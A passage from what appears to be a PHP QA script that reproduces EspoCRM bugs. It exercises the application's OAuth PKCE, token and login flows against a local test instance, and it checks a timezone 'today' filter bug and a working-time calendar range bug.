    // Phase 4: Physically sweep newly created EmailAddress & PhoneNumber rows and their polymorphic
    // EntityEmailAddress / EntityPhoneNumber links (for ALL entity types, not just User) so `--skip-install`
    // repeat runs never inherit stale opt_out / invalid flags from earlier runs (e.g., BUG-17).
    $steps[] = static function () use ($getNewIds, $deleteByAttr): void {
        $newEmailAddressIds = $getNewIds(EmailAddress::ENTITY_TYPE);
        if ($newEmailAddressIds !== []) {
            $deleteByAttr('EntityEmailAddress', 'emailAddressId', $newEmailAddressIds);
            $deleteByAttr(EmailAddress::ENTITY_TYPE, 'id', $newEmailAddressIds);
        }

        $newPhoneNumberIds = $getNewIds(PhoneNumber::ENTITY_TYPE);
        if ($newPhoneNumberIds !== []) {
            $deleteByAttr('EntityPhoneNumber', 'phoneNumberId', $newPhoneNumberIds);
            $deleteByAttr(PhoneNumber::ENTITY_TYPE, 'id', $newPhoneNumberIds);
        }
    };

    reproRunCleanupSteps(...$steps);
}

/**
 * Create a real Confidential OAuthClient + Active OAuthClientSecret in MariaDB.
 *
 * @param ?list<string> $scopes
 * @return array{client: OAuthClient, identifier: string, secret: string, redirectUri: string}
 */
function reproCreateOAuthClient(Application $setupApp, string $prefix, ?array $scopes = null): array
{
    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $redirectUri = 'https://qa.example.test/oauth/callback';
    $effectiveScopes = $scopes ?? [AclScope::GLOBAL];

    /** @var OAuthClient $client */
    $client = $em->createEntity(OAuthClient::ENTITY_TYPE, [
        'name' => 'QA OAuth Client ' . $prefix,
        OAuthClient::FIELD_CLIENT_TYPE => OAuthClientType::Confidential->value,
        OAuthClient::FIELD_STATUS => OAuthClient::STATUS_ACTIVE,
        OAuthClient::FIELD_SCOPES => $effectiveScopes,
        OAuthClient::FIELD_REDIRECT_URIS => [$redirectUri],
    ]);

    $identifier = $client->getIdentifier();
    if ($identifier === null) {
        throw new RuntimeException("OAuthClient hook did not generate identifier for '{$prefix}'.");
    }

    /** @var OAuthClientSecret $clientSecret */
    $clientSecret = $em->createEntity(OAuthClientSecret::ENTITY_TYPE, [
        OAuthClientSecret::ATTR_CLIENT_ID => $client->getId(),
        OAuthClientSecret::FIELD_STATUS => OAuthClientSecret::STATUS_ACTIVE,
    ]);

    $secret = (string) $clientSecret->get(OAuthClientSecret::FIELD_VALUE);
    if ($secret === '') {
        throw new RuntimeException("OAuthClientSecret hook did not generate secret value for '{$prefix}'.");
    }

    return [
        'client' => $client,
        'identifier' => $identifier,
        'secret' => $secret,
        'redirectUri' => $redirectUri,
    ];
}

/**
 * Issue a real OAuth2 PKCE authorization code through EspoCRM's Authorize + AuthorizeComplete
 * entry points using an isolated in-memory Session and real user authentication.
 *
 * @param ?list<string> $scopes
 * @return array{code: string, codeVerifier: string}
 */
function reproIssueOAuthAuthCode(
    ApplicationParams $applicationParams,
    string $clientIdentifier,
    string $redirectUri,
    string $userName,
    string $password,
    ?array $scopes = null,
): array {
    $effectiveScopes = $scopes ?? [AclScope::GLOBAL];
    $scopeString = implode(' ', $effectiveScopes);
    $codeVerifier = 'qa_pkce_verifier_' . bin2hex(random_bytes(24));
    $codeChallenge = rtrim(
        strtr(base64_encode(hash('sha256', $codeVerifier, true)), '+/', '-_'),
        '='
    );
    $state = 'qa_oauth_state_' . bin2hex(random_bytes(8));

    $session = new class () implements Session {
        /** @var array<string, mixed> */
        private array $store = [];

        public function get(string $key): mixed
        {
            return $this->store[$key] ?? null;
        }

        public function set(string $key, mixed $value): self
        {
            $this->store[$key] = $value;

            return $this;
        }

        public function clear(string $key): void
        {
            unset($this->store[$key]);
        }

        public function clearAll(): void
        {
            $this->store = [];
        }

        public function has(string $key): bool
        {
            return array_key_exists($key, $this->store);
        }
    };

    $parentBinding = $applicationParams->binding;
    $sessionParams = new ApplicationParams(
        noErrorHandler: $applicationParams->noErrorHandler,
        binding: new class ($session, $parentBinding) implements BindingProcessor {
            public function __construct(
                private Session $session,
                private ?BindingProcessor $parentBinding,
            ) {}

            public function process(Binder $binder): void
            {
                if ($this->parentBinding !== null) {
                    $this->parentBinding->process($binder);
                }
                $binder->bindInstance(Session::class, $this->session);
            }
        },
        services: $applicationParams->services,
    );

    // Step 1: Real GET /oauth/authorize via OAuthServer\EntryPoints\Authorize.
    $startApp = new Application($sessionParams);
    $startPsrReq = (new ServerRequestFactory())
        ->createServerRequest('GET', 'https://qa.example.test/oauth/authorize', [
            'REMOTE_ADDR' => '127.0.0.1',
            'REQUEST_TIME_FLOAT' => microtime(true),
        ])
        ->withQueryParams([
            'response_type' => 'code',
            'client_id' => $clientIdentifier,
            'redirect_uri' => $redirectUri,
            'scope' => $scopeString,
            'code_challenge' => $codeChallenge,
            'code_challenge_method' => 'S256',
            'state' => $state,
        ]);
    $startResp = new ResponseWrapper(new Response());
    $startApp->getInjectableFactory()->create(OAuthAuthorizeEntryPoint::class)->run(
        new RequestWrapper($startPsrReq),
        $startResp,
    );
    if ($startResp->getStatusCode() !== 200) {
        throw new RuntimeException(sprintf(
            'OAuth Authorize entry point failed for client "%s" (status=%d, body=%s).',
            $clientIdentifier,
            $startResp->getStatusCode(),
            substr((string) $startResp->getBody(), 0, 300),
        ));
    }

    // Step 2: Real POST ?entryPoint=oAuthAuthorizeComplete as the authenticated user.
    $userApp = reproBootAuthenticatedApp($sessionParams, $userName, $password);
    $completeForm = [
        'clientId' => $clientIdentifier,
        'approved' => 'true',
        'scopes' => $scopeString,
    ];
    $completePsrReq = (new ServerRequestFactory())
        ->createServerRequest('POST', 'https://qa.example.test/?entryPoint=oAuthAuthorizeComplete', [
            'REMOTE_ADDR' => '127.0.0.1',
            'REQUEST_TIME_FLOAT' => microtime(true),
        ])
        ->withHeader('Content-Type', 'application/x-www-form-urlencoded')
        ->withParsedBody($completeForm);
    $completePsrReq->getBody()->write(http_build_query($completeForm));
    $completePsrReq->getBody()->rewind();

    $completeResp = new ResponseWrapper(new Response());
    $userApp->getInjectableFactory()->create(OAuthAuthorizeCompleteEntryPoint::class)->run(
        new RequestWrapper($completePsrReq),
        $completeResp,
    );

    if ($completeResp->getStatusCode() !== 302) {
        throw new RuntimeException(sprintf(
            'OAuth AuthorizeComplete entry point failed for user "%s" (status=%d, body=%s).',
            $userName,
            $completeResp->getStatusCode(),
            substr((string) $completeResp->getBody(), 0, 300),
        ));
    }

    $location = (string) ($completeResp->getHeader('Location') ?? '');
    $queryStr = (string) parse_url($location, PHP_URL_QUERY);
    parse_str($queryStr, $queryParams);
    $code = $queryParams['code'] ?? null;
    $returnedState = $queryParams['state'] ?? null;

    if (!is_string($code) || $code === '' || $returnedState !== $state) {
        throw new RuntimeException("Failed to extract OAuth2 authorization code from Location '{$location}'.");
    }

    return [
        'code' => $code,
        'codeVerifier' => $codeVerifier,
    ];
}

/**
 * Invoke real OAuthServer\EntryPoints\Token::run() (POST /oauth/token) on a fresh unauthenticated Application.
 *
 * @param array<string, string> $body
 * @return array{status: int, json: array<string, mixed>, raw: string}
 */
function reproCallOAuthToken(ApplicationParams $applicationParams, array $body): array
{
    // Match Core\EntryPoint\Starter::processRequestInternal() for NoAuth entry points (`oAuthToken`):
    // boot a fresh Application (loading fresh config-internal.php) and bind the system user before Token::run().
    $app = new Application($applicationParams);
    $app->setupSystemUser();

    /** @var OAuthTokenEntryPoint $tokenEntryPoint */
    $tokenEntryPoint = $app->getInjectableFactory()->create(OAuthTokenEntryPoint::class);

    $psrRequest = (new ServerRequestFactory())
        ->createServerRequest('POST', 'https://qa.example.test/oauth/token', [
            'REMOTE_ADDR' => '127.0.0.1',
            'REQUEST_TIME_FLOAT' => microtime(true),
        ])
        ->withHeader('Content-Type', 'application/x-www-form-urlencoded')
        ->withParsedBody($body);
    $psrRequest->getBody()->write(http_build_query($body));
    $psrRequest->getBody()->rewind();

    $response = new ResponseWrapper(new Response());
    $tokenEntryPoint->run(new RequestWrapper($psrRequest), $response);
    $raw = (string) $response->getBody();
    $decoded = json_decode($raw, true);

    return [
        'status' => $response->getStatusCode(),
        'json' => is_array($decoded) ? $decoded : [],
        'raw' => $raw,
    ];
}

/**
 * Boot a fresh EspoCRM Application authenticated via a real OAuth2 Bearer access token
 * through Core\Api\AuthBuilderFactory -> Core\Api\Auth::process() (header-driven OAuth dispatch).
 */
function reproBootBearerOAuthApp(ApplicationParams $applicationParams, string $accessToken): Application
{
    $app = new Application($applicationParams);

    $psrRequest = (new ServerRequestFactory())
        ->createServerRequest('GET', '/api/v1/App/user', [
            'REMOTE_ADDR' => '127.0.0.1',
            'REQUEST_TIME_FLOAT' => microtime(true),
        ])
        ->withHeader('Authorization', 'Bearer ' . $accessToken);

    $authentication = $app->getInjectableFactory()->create(Authentication::class);
    $apiAuth = $app->getInjectableFactory()
        ->create(AuthBuilderFactory::class)
        ->create()
        ->setAuthentication($authentication)
        ->setAuthRequired(true)
        ->build();

    $response = new ResponseWrapper(new Response());
    $result = $apiAuth->process(new RequestWrapper($psrRequest), $response);
    /** @var ApplicationState $appState */
    $appState = $app->getContainer()->getByClass(ApplicationState::class);

    if (!$result->isResolved() || !$appState->hasUser()) {
        $rawBody = (string) $response->getBody();
        $decoded = json_decode($rawBody, true);
        $reason = is_array($decoded) && is_string($decoded['error_description'] ?? null)
            ? $decoded['error_description']
            : (is_array($decoded) && is_string($decoded['error'] ?? null)
                ? $decoded['error']
                : sprintf('HTTP %d', $response->getStatusCode()));

        throw new RuntimeException("OAuth Bearer authentication failed: {$reason}");
    }

    return $app;
}

/**
 * Attempt real OAuth Bearer authentication through Core\Api\AuthBuilderFactory -> Core\Api\Auth::process().
 *
 * @return array{success: bool, userId: ?string, failReason: ?string}
 */
function reproTryBearerOAuthLogin(ApplicationParams $applicationParams, string $accessToken): array
{
    $app = new Application($applicationParams);

    $psrRequest = (new ServerRequestFactory())
        ->createServerRequest('GET', '/api/v1/App/user', [
            'REMOTE_ADDR' => '127.0.0.1',
            'REQUEST_TIME_FLOAT' => microtime(true),
        ])
        ->withHeader('Authorization', 'Bearer ' . $accessToken);

    $authentication = $app->getInjectableFactory()->create(Authentication::class);
    $apiAuth = $app->getInjectableFactory()
        ->create(AuthBuilderFactory::class)
        ->create()
        ->setAuthentication($authentication)
        ->setAuthRequired(true)
        ->build();

    $response = new ResponseWrapper(new Response());
    $result = $apiAuth->process(new RequestWrapper($psrRequest), $response);
    /** @var ApplicationState $appState */
    $appState = $app->getContainer()->getByClass(ApplicationState::class);
    $hasUser = $appState->hasUser();
    $success = $result->isResolved() && $hasUser;

    $failReason = null;
    if (!$success) {
        $rawBody = (string) $response->getBody();
        $decoded = json_decode($rawBody, true);
        if (is_array($decoded) && is_string($decoded['error_description'] ?? null)) {
            $failReason = $decoded['error_description'];
        } elseif (is_array($decoded) && is_string($decoded['error'] ?? null)) {
            $failReason = $decoded['error'];
        } else {
            $failReason = sprintf('HTTP %d', $response->getStatusCode());
        }
    }

    return [
        'success' => $success,
        'userId' => $hasUser ? $appState->getUser()->getId() : null,
        'failReason' => $failReason,
    ];
}

/**
 * Authenticate via username + password with Espo-Authorization header to mint a real AuthToken row.
 */
function reproIssueAuthToken(
    ApplicationParams $applicationParams,
    string $userName,
    string $password,
): string {
    $app = new Application($applicationParams);

    $psrRequest = (new ServerRequestFactory())
        ->createServerRequest('GET', '/api/v1/App/user', [
            'REMOTE_ADDR' => '127.0.0.1',
            'REQUEST_TIME_FLOAT' => microtime(true),
        ])
        ->withHeader(HeaderKey::AUTHORIZATION, base64_encode($userName . ':' . $password));

    $authData = AuthenticationData::create()
        ->withUsername($userName)
        ->withPassword($password);

    $auth = $app->getInjectableFactory()->create(Authentication::class);
    $result = $auth->login($authData, new RequestWrapper($psrRequest), new ResponseWrapper(new Response()));

    if (!$result->isSuccess()) {
        $reason = (string) ($result->getFailReason() ?? 'unknown');

        throw new RuntimeException("reproIssueAuthToken failed for '{$userName}': {$reason}");
    }

    $token = $result->getUser()?->get(User::FIELD_TOKEN);
    if (!is_string($token) || $token === '') {
        throw new RuntimeException("reproIssueAuthToken did not return a non-empty AuthToken for '{$userName}'.");
    }

    return $token;
}

/**
 * Attempt real token-based login via Authentication::login() using a previously issued AuthToken.
 */
function reproTryAuthTokenLogin(
    ApplicationParams $applicationParams,
    string $userName,
    string $token,
): bool {
    $app = new Application($applicationParams);

    $psrRequest = (new ServerRequestFactory())
        ->createServerRequest('GET', '/api/v1/App/user', [
            'REMOTE_ADDR' => '127.0.0.1',
            'REQUEST_TIME_FLOAT' => microtime(true),
        ])
        ->withHeader(HeaderKey::AUTHORIZATION, base64_encode($userName . ':' . $token))
        ->withHeader(HeaderKey::AUTHORIZATION_BY_TOKEN, 'true');

    $authData = AuthenticationData::create()
        ->withUsername($userName)
        ->withPassword($token);

    $auth = $app->getInjectableFactory()->create(Authentication::class);
    $result = $auth->login($authData, new RequestWrapper($psrRequest), new ResponseWrapper(new Response()));

    return $result->isSuccess();
}

/**
 * BUG-01: All-day Meeting / pure-date Opportunity `today` filter drops non-UTC timezone.
 *
 * @return array<string, mixed>
 */
function runBug01TimezoneAllDayDateFilter(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_01_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);

    $systemTimeZone = (string) ($config->get('timeZone') ?? 'UTC');

    $userName = 'repro_bug01_tz_user';
    $userPassword = 'Bug01UserPass123!';

    $tzUser = reproCreateRegularUserWithRole($setupApp, $userName, $userPassword, [
        Meeting::ENTITY_TYPE => [
            'create' => 'yes',
            'read' => 'all',
            'edit' => 'all',
            'delete' => 'all',
        ],
        Opportunity::ENTITY_TYPE => [
            'create' => 'yes',
            'read' => 'all',
            'edit' => 'all',
            'delete' => 'all',
        ],
    ]);

    $preferences = $em->getEntityById(Preferences::ENTITY_TYPE, $tzUser->getId());
    if (!$preferences instanceof Preferences) {
        throw new RuntimeException('Could not load Preferences entity for BUG-01 user.');
    }

    // Bounded 2-attempt retry loop in case UTC or local midnight rolls over mid-run.
    for ($attempt = 1; $attempt <= 2; $attempt++) {
        $tzInfo = reproPickDivergentTimezone();
        $divergentTz = $tzInfo['timeZone'];
        $utcToday = $tzInfo['utcToday'];
        $userToday = $tzInfo['userToday'];

        // Persist Preferences.timeZone = $divergentTz in MariaDB for this attempt.
        $preferences->set('timeZone', $divergentTz);
        $em->saveEntity($preferences);

        $namePrefix = $attempt === 1 ? 'BUG01' : "BUG01_R{$attempt}";

        // Part A fixtures: two all-day Planned meetings (one on user's local today, one on UTC today).
        $userTodayMeeting = $em->createEntity(Meeting::ENTITY_TYPE, [
            'name' => "{$namePrefix} User Today All-Day Meeting",
            Meeting::FIELD_STATUS => Meeting::STATUS_PLANNED,
            Meeting::FIELD_IS_ALL_DAY => true,
            Meeting::FIELD_DATE_START_DATE => $userToday,
            Meeting::FIELD_DATE_END_DATE => $userToday,
            'assignedUserId' => $tzUser->getId(),
        ]);

        $utcTodayMeeting = $em->createEntity(Meeting::ENTITY_TYPE, [
            'name' => "{$namePrefix} UTC Today All-Day Meeting",
            Meeting::FIELD_STATUS => Meeting::STATUS_PLANNED,
            Meeting::FIELD_IS_ALL_DAY => true,
            Meeting::FIELD_DATE_START_DATE => $utcToday,
            Meeting::FIELD_DATE_END_DATE => $utcToday,
            'assignedUserId' => $tzUser->getId(),
        ]);

        // Part B fixtures: two Opportunities with pure-date closeDate (user's local today vs UTC today).
        $userTodayOpportunity = $em->createEntity(Opportunity::ENTITY_TYPE, [
            'name' => "{$namePrefix} User Today Opportunity",
            Opportunity::FIELD_STAGE => 'Prospecting',
            Opportunity::FIELD_AMOUNT => 1000,
            'amountCurrency' => 'USD',
            Opportunity::FIELD_CLOSE_DATE => $userToday,
            'assignedUserId' => $tzUser->getId(),
        ]);

        $utcTodayOpportunity = $em->createEntity(Opportunity::ENTITY_TYPE, [
            'name' => "{$namePrefix} UTC Today Opportunity",
            Opportunity::FIELD_STAGE => 'Prospecting',
            Opportunity::FIELD_AMOUNT => 1000,
            'amountCurrency' => 'USD',
            Opportunity::FIELD_CLOSE_DATE => $utcToday,
            'assignedUserId' => $tzUser->getId(),
        ]);

        // Authenticate as the non-UTC user in a fresh Application container.
        $userApp = reproBootAuthenticatedApp($applicationParams, $userName, $userPassword);
        $userContainer = $userApp->getContainer();

        /** @var ServiceContainer $serviceContainer */
        $serviceContainer = $userContainer->getByClass(ServiceContainer::class);
        $selectBuilderFactory = $userApp->getInjectableFactory()->create(SelectBuilderFactory::class);
        /** @var EntityManager $userEm */
        $userEm = $userContainer->getByClass(EntityManager::class);

        // Part A: Real Record\Service::find() on Meeting with primaryFilter = 'todays',
        // scoped strictly to BUG-01's two fixture IDs so records from other bugs/attempts cannot pollute limit=20.
        $meetingScopeItem = ItemBuilder::create()
            ->setType(WhereItemType::IN)
            ->setAttribute('id')
            ->setValue([$userTodayMeeting->getId(), $utcTodayMeeting->getId()])
            ->build();

        $meetingSearchParams = SearchParams::fromRaw([
            'primaryFilter' => 'todays',
        ])->withWhere($meetingScopeItem);

        $meetingCollection = $serviceContainer
            ->getByClass(Meeting::class)
            ->find($meetingSearchParams);

        $meetingIds = [];
        $meetingNames = [];
        foreach ($meetingCollection->getCollection() as $m) {
            $meetingIds[] = $m->getId();
            $meetingNames[] = (string) $m->get('name');
        }

        $meetingQuery = $selectBuilderFactory->create()
            ->from(Meeting::ENTITY_TYPE)
            ->withStrictAccessControl()
            ->withSearchParams($meetingSearchParams)
            ->build();
        $meetingSql = $userEm->getQueryComposer()->compose($meetingQuery);

        // Part B: Pure-date Opportunity.closeDate with ItemBuilder + Data\Date($divergentTz)
        // round-tripped through BOTH SearchParams::withWhere() and SearchParams::withWhereAdded()
        // (both invoke Item::getRaw() -> Item::fromRaw()), scoped strictly to BUG-01's two Opportunities.
        $oppWhereItem = ItemBuilder::create()
            ->setType(WhereItemType::TODAY)
            ->setAttribute(Opportunity::FIELD_CLOSE_DATE)
            ->setData(WhereDateData::create()->withTimeZone($divergentTz))
            ->build();

        $oppItemRaw = $oppWhereItem->getRaw();
        $rawPreservesDateFlag = array_key_exists('date', $oppItemRaw) && $oppItemRaw['date'] === true;

        $oppScopeItem = ItemBuilder::create()
            ->setType(WhereItemType::IN)
            ->setAttribute('id')
            ->setValue([$userTodayOpportunity->getId(), $utcTodayOpportunity->getId()])
            ->build();

        $oppSearchParamsWithWhere = SearchParams::create()
            ->withWhere($oppWhereItem)
            ->withWhereAdded($oppScopeItem);
        $oppSearchParamsWithWhereAdded = SearchParams::create()
            ->withWhere($oppScopeItem)
            ->withWhereAdded($oppWhereItem);

        $oppService = $serviceContainer->getByClass(Opportunity::class);
        $oppCollectionWithWhere = $oppService->find($oppSearchParamsWithWhere);
        $oppCollectionWithWhereAdded = $oppService->find($oppSearchParamsWithWhereAdded);

        $oppIdsWithWhere = [];
        $oppNamesWithWhere = [];
        foreach ($oppCollectionWithWhere->getCollection() as $opp) {
            $oppIdsWithWhere[] = $opp->getId();
            $oppNamesWithWhere[] = (string) $opp->get('name');
        }

        $oppIdsWithWhereAdded = [];
        foreach ($oppCollectionWithWhereAdded->getCollection() as $opp) {
            $oppIdsWithWhereAdded[] = $opp->getId();
        }

        $oppQuery = $selectBuilderFactory->create()
            ->from(Opportunity::ENTITY_TYPE)
            ->withStrictAccessControl()
            ->withSearchParams($oppSearchParamsWithWhereAdded)
            ->build();
        $oppSql = $userEm->getQueryComposer()->compose($oppQuery);

        // Guard against UTC or user-local midnight rollover mid-execution; retry once before failing.
        $postNowUtc = new DateTimeImmutable('now', new DateTimeZone('UTC'));
        $postUtcToday = $postNowUtc->format('Y-m-d');
        $postUserToday = $postNowUtc->setTimezone(new DateTimeZone($divergentTz))->format('Y-m-d');
        if ($postUtcToday !== $utcToday || $postUserToday !== $userToday) {
            if ($attempt < 2) {
                continue;
            }

            throw new RuntimeException(
                "Date rolled over mid-check on attempt {$attempt} (UTC {$utcToday}->{$postUtcToday}, "
                . "{$divergentTz} {$userToday}->{$postUserToday}); re-run for deterministic verdict."
            );
        }

        $meetingReproduced = in_array($utcTodayMeeting->getId(), $meetingIds, true)
            && !in_array($userTodayMeeting->getId(), $meetingIds, true);
        $meetingFixed = in_array($userTodayMeeting->getId(), $meetingIds, true)
            && !in_array($utcTodayMeeting->getId(), $meetingIds, true);
        $meetingValid = $meetingReproduced || $meetingFixed;

        $oppReproduced = !$rawPreservesDateFlag
            && in_array($utcTodayOpportunity->getId(), $oppIdsWithWhere, true)
            && !in_array($userTodayOpportunity->getId(), $oppIdsWithWhere, true)
            && in_array($utcTodayOpportunity->getId(), $oppIdsWithWhereAdded, true)
            && !in_array($userTodayOpportunity->getId(), $oppIdsWithWhereAdded, true);
        $oppFixed = $rawPreservesDateFlag
            && in_array($userTodayOpportunity->getId(), $oppIdsWithWhere, true)
            && !in_array($utcTodayOpportunity->getId(), $oppIdsWithWhere, true)
            && in_array($userTodayOpportunity->getId(), $oppIdsWithWhereAdded, true)
            && !in_array($utcTodayOpportunity->getId(), $oppIdsWithWhereAdded, true);
        $oppValid = $oppReproduced || $oppFixed;

        if (!$meetingValid || !$oppValid) {
            $status = 'ERROR';
        } elseif ($meetingFixed && $oppFixed) {
            $status = 'FIXED';
        } else {
            $status = 'REPRODUCED';
        }

        return [
            'bugId' => BUG_01_ID,
            'status' => $status,
            'expected' => "With system timeZone='{$systemTimeZone}' and user Preferences.timeZone='{$divergentTz}' "
                . "(userToday={$userToday}, utcToday={$utcToday}), Meeting primaryFilter='todays' must return "
                . "the {$userToday} all-day Meeting (not {$utcToday}), and Opportunity closeDate='today' with "
                . "Data\\Date('{$divergentTz}') must preserve 'date'=>true in Item::getRaw() and return the "
                . "{$userToday} Opportunity (not {$utcToday}).",
            'actual' => sprintf(
                'Meeting todays returned [%s] (partA=%s); Item::getRaw() dateFlag=%s, Opportunity closeDate today returned [%s] (partB=%s).',
                implode(', ', $meetingNames),
                $meetingReproduced ? 'REPRODUCED' : ($meetingFixed ? 'FIXED' : 'UNEXPECTED'),
                $rawPreservesDateFlag ? 'true' : 'MISSING',
                implode(', ', $oppNamesWithWhere),
                $oppReproduced ? 'REPRODUCED' : ($oppFixed ? 'FIXED' : 'UNEXPECTED'),
            ),
            'evidence' => [
                'attempt' => $attempt,
                'systemTimeZone' => $systemTimeZone,
                'userTimeZone' => $divergentTz,
                'utcNow' => $tzInfo['utcNow'],
                'userNow' => $tzInfo['userNow'],
                'utcToday' => $utcToday,
                'userToday' => $userToday,
                'partA_meetingAllDay' => [
                    'verdict' => $meetingReproduced ? 'REPRODUCED' : ($meetingFixed ? 'FIXED' : 'ERROR'),
                    'userTodayMeetingId' => $userTodayMeeting->getId(),
                    'utcTodayMeetingId' => $utcTodayMeeting->getId(),
                    'returnedIds' => $meetingIds,
                    'returnedNames' => $meetingNames,
                    'sql' => $meetingSql,
                ],
                'partB_opportunityCloseDateGetRaw' => [
                    'verdict' => $oppReproduced ? 'REPRODUCED' : ($oppFixed ? 'FIXED' : 'ERROR'),
                    'itemGetRaw' => $oppItemRaw,
                    'rawPreservesDateFlag' => $rawPreservesDateFlag,
                    'userTodayOpportunityId' => $userTodayOpportunity->getId(),
                    'utcTodayOpportunityId' => $utcTodayOpportunity->getId(),
                    'returnedIdsWithWhere' => $oppIdsWithWhere,
                    'returnedIdsWithWhereAdded' => $oppIdsWithWhereAdded,
                    'returnedNames' => $oppNamesWithWhere,
                    'sql' => $oppSql,
                ],
            ],
            'sourceFile' => $sourceFile,
        ];
    }

    throw new RuntimeException('BUG-01 date-rollover retry loop exhausted unexpectedly.');
}

/**
 * BUG-02: Coupled WorkingTime double bug:
 *  - Part A: UserCalendar::fetchRanges()/fetchUserRanges(), TeamCalendar::fetchRanges(), and
 *            SpecificCalendar::fetchRanges() use tautological OrGroup
 *            (`dateEnd >= $from OR dateStart <= $to`), performing a full-table scan and
 *            leaking out-of-window ranges from far past (2019/2020) and far future (2030/2031).
 *  - Part B: Extractor::extract() & Extractor::extractAllDay() compute
 *            `$toDate = $from->modify('+1 day')` instead of `$to->modify('+1 day')`,
 *            dropping days 3-5 (including 2026-05-04) whenever the Calendar filters properly.
 *
 * @return array<string, mixed>
 */
function runBug02WorkingTimeCoupledDoubleBug(Application $setupApp): array
{
    $sourceFile = BUG_SOURCE_FILES[BUG_02_ID];

    $container = $setupApp->getContainer();

    /** @var EntityManager $em */
    $em = $container->getByClass(EntityManager::class);

    // Create a real WorkingTimeCalendar (Mon-Fri 09:00-17:00 UTC) for calendar-linked ranges (fetchRanges).
    $calendarEntity = $em->createEntity(WorkingTimeCalendar::ENTITY_TYPE, [
        'name' => 'BUG02 Working Time Calendar',
        'timeZone' => 'UTC',
        'timeRanges' => [['09:00', '17:00']],
        'weekday0' => false,
        'weekday1' => true,
        'weekday2' => true,
        'weekday3' => true,
        'weekday4' => true,
        'weekday5' => true,
        'weekday6' => false,
    ]);

    if (!$calendarEntity instanceof WorkingTimeCalendar) {
        throw new RuntimeException('Expected WorkingTimeCalendar entity.');
    }

    $wtUser = $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => 'repro_bug02_wt_user',
        'firstName' => 'QA',
        'lastName' => 'Bug02WorkingTime',
        User::FIELD_TYPE => User::TYPE_REGULAR,
        User::FIELD_IS_ACTIVE => true,
        'workingTimeCalendarId' => $calendarEntity->getId(),
    ]);

    if (!$wtUser instanceof User) {
        throw new RuntimeException('Expected User entity for BUG-02.');
    }

    // Create a Team linked to $calendarEntity to exercise TeamCalendar::fetchRanges().
    $wtTeam = $em->createEntity(Team::ENTITY_TYPE, [
        'name' => 'BUG02 Working Time Team',
        'workingTimeCalendarId' => $calendarEntity->getId(),
    ]);

    if (!$wtTeam instanceof Team) {
        throw new RuntimeException('Expected Team entity for BUG-02.');
    }

    // Create 3 real WorkingTimeRange rows in MariaDB linked to $calendarEntity
    // (tests UserCalendar::fetchRanges, TeamCalendar::fetchRanges, SpecificCalendar::fetchRanges):
    // Range A (far past: 2020-01-01..2020-01-05)
    // Range B (far future: 2030-06-01..2030-06-05)
    // Range C (in-window holiday on Monday day 4: 2026-05-04..2026-05-04)
    $rangeSpecs = [
        ['name' => 'BUG02 Range A Far Past', 'dateStart' => '2020-01-01', 'dateEnd' => '2020-01-05'],
        ['name' => 'BUG02 Range B Far Future', 'dateStart' => '2030-06-01', 'dateEnd' => '2030-06-05'],
        ['name' => 'BUG02 Range C In-Window Holiday', 'dateStart' => '2026-05-04', 'dateEnd' => '2026-05-04'],
    ];

    $createdRangeIds = [];
    foreach ($rangeSpecs as $spec) {
        $range = $em->createEntity(WorkingTimeRange::ENTITY_TYPE, [
            'name' => $spec['name'],
            'type' => WorkingTimeRange::TYPE_NON_WORKING,
            'dateStart' => $spec['dateStart'],
            'dateEnd' => $spec['dateEnd'],
        ]);
        $em->getRelation($range, 'calendars')->relate($calendarEntity);
        $createdRangeIds[$spec['name']] = $range->getId();
    }

    // Create a second empty WorkingTimeCalendar + User with 3 user-linked WorkingTimeRange rows
    // so UserCalendar::fetchUserRanges() (lines 270-279) is tested independently of fetchRanges().
    $userRangesCalendar = $em->createEntity(WorkingTimeCalendar::ENTITY_TYPE, [
        'name' => 'BUG02 Empty Calendar For User Ranges',
        'timeZone' => 'UTC',
        'timeRanges' => [['09:00', '17:00']],
        'weekday0' => false,
        'weekday1' => true,
        'weekday2' => true,
        'weekday3' => true,
        'weekday4' => true,
        'weekday5' => true,
        'weekday6' => false,
    ]);

    if (!$userRangesCalendar instanceof WorkingTimeCalendar) {
        throw new RuntimeException('Expected second WorkingTimeCalendar entity for BUG-02.');
    }

    $wtUserForUserRanges = $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => 'repro_bug02_wt_user_ranges',
        'firstName' => 'QA',
        'lastName' => 'Bug02UserRanges',
        User::FIELD_TYPE => User::TYPE_REGULAR,
        User::FIELD_IS_ACTIVE => true,
        'workingTimeCalendarId' => $userRangesCalendar->getId(),
    ]);

    if (!$wtUserForUserRanges instanceof User) {
        throw new RuntimeException('Expected second User entity for BUG-02.');
    }

    $userRangeSpecs = [
        ['name' => 'BUG02 UserRange A Far Past', 'dateStart' => '2019-01-01', 'dateEnd' => '2019-01-02'],
        ['name' => 'BUG02 UserRange B Far Future', 'dateStart' => '2031-06-01', 'dateEnd' => '2031-06-02'],
        ['name' => 'BUG02 UserRange C In-Window Holiday', 'dateStart' => '2026-05-04', 'dateEnd' => '2026-05-04'],
    ];

    $createdUserRangeIds = [];
    foreach ($userRangeSpecs as $spec) {
        $range = $em->createEntity(WorkingTimeRange::ENTITY_TYPE, [
            'name' => $spec['name'],
            'type' => WorkingTimeRange::TYPE_NON_WORKING,
            'dateStart' => $spec['dateStart'],
            'dateEnd' => $spec['dateEnd'],
        ]);
        $em->getRelation($range, 'users')->relate($wtUserForUserRanges);
        $createdUserRangeIds[$spec['name']] = $range->getId();
    }

    // Boot a dedicated real Application with SQL query logging enabled via DefaultSqlExecutor
    // so we observe the verbatim MariaDB SQL executed by UserCalendar::fetchUserRanges() & fetchRanges().
    $sqlLoggingBinding = new class () implements BindingProcessor {
        public function process(Binder $binder): void
        {
            $binder->bindCallback(
                OrmConfigDataProvider::class,
                static fn (Config $config): OrmConfigDataProvider => new class ($config) extends OrmConfigDataProvider {
                    public function logSql(): bool
                    {
                        return true;
                    }
                }
            );
        }
    };

    $sqlCaptureHandler = new class () extends AbstractProcessingHandler {
        /** @var array<int, string> */
        private array $capturedSql = [];

        public function __construct()
        {
            parent::__construct(Level::Info);
        }

        public function reset(): void
        {
            $this->capturedSql = [];
        }

        /**
         * @return array<int, string>
         */
